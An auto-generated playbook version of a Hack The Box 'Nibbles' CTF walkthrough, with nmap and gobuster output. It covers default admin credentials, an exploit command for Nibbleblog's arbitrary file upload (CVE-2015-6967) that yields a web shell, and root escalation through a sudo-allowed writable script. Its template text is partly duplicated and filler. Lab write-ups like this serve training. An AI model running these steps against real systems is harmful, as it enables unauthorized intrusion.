# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3C39EC99D03D1C59`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Nibbles/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Nibbles/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Page check Then we would find /nibbleblog/ By search this version, I found Nibbleblog 4.0.3 - Arbitrary File Upload (CVE-2015-6967) So let's exploit it. In this place, we need the credentials of admin in the page http://{target_ip}/nibbleblog/admin.php I try the default passwords and get the target admin:nibbles Then we just run the exploit script and get the shell python3 exploit.py --url http://{target_ip}/nibbleblog/ --username admin --password nibbles --payload shell.php That means, we can just change the monitor.sh to a shell script and we can run it with root just change the file /home/nibbler/personal/stuff/monitor.sh echo "/bin/bash" > monitor.sh and chmod +x monitor.sh Just sudo /home/nibbler/personal/stuff/monitor.sh Then we get the root shell.

## Concept

1,Recon Page check Then we would find /nibbleblog/ By search this version, I found Nibbleblog 4.0.3 - Arbitrary File Upload (CVE-2015-6967) So let's exploit it. In this place, we need the credentials of admin in the page http://{target_ip}/nibbleblog/admin.php I try the default passwords and get the target admin:nibbles Then we just run the exploit script and get the shell python3 exploit.py --url http://{target_ip}/nibbleblog/ --username admin --password nibbles --payload shell.php That means, we can just change the monitor.sh to a shell script and we can run it with root just change the file /home/nibbler/personal/stuff/monitor.sh echo "/bin/bash" > monitor.sh and chmod +x monitor.sh Just sudo /home/nibbler/personal/stuff/monitor.sh Then we get the root shell.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c4:f8:ad:e8:f8:04:77:de:cf:15:0d:63:0a:18:7e:49 (RSA)
|   256 22:8f:b1:97:bf:0f:17:08:fc:7e:2c:8f:e9:77:3a:48 (ECDSA)
|_  256 e6:ac:27:a3:b5:a9:f1:12:3c:34:a5:5d:5b:eb:3d:e9 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
Hello world!

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
gobuster dir -u http://{target_ip}/nibbleblog/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/nibbleblog/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/content              (Status: 301) [Size: 323] [--> http://{target_ip}/nibbleblog/content/]
/themes               (Status: 301) [Size: 322] [--> http://{target_ip}/nibbleblog/themes/]
/admin                (Status: 301) [Size: 321] [--> http://{target_ip}/nibbleblog/admin/]
/plugins              (Status: 301) [Size: 323] [--> http://{target_ip}/nibbleblog/plugins/]
/README               (Status: 200) [Size: 4628]
/languages            (Status: 301) [Size: 325] [--> http://{target_ip}/nibbleblog/languages/]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01

Site: http://www.nibbleblog.com
Blog: http://blog.nibbleblog.com
Help & Support: http://forum.nibbleblog.com
Documentation: http://docs.nibbleblog.com

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
sudo -l
Matching Defaults entries for nibbler on Nibbles:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Nibbles/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Nibbles/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
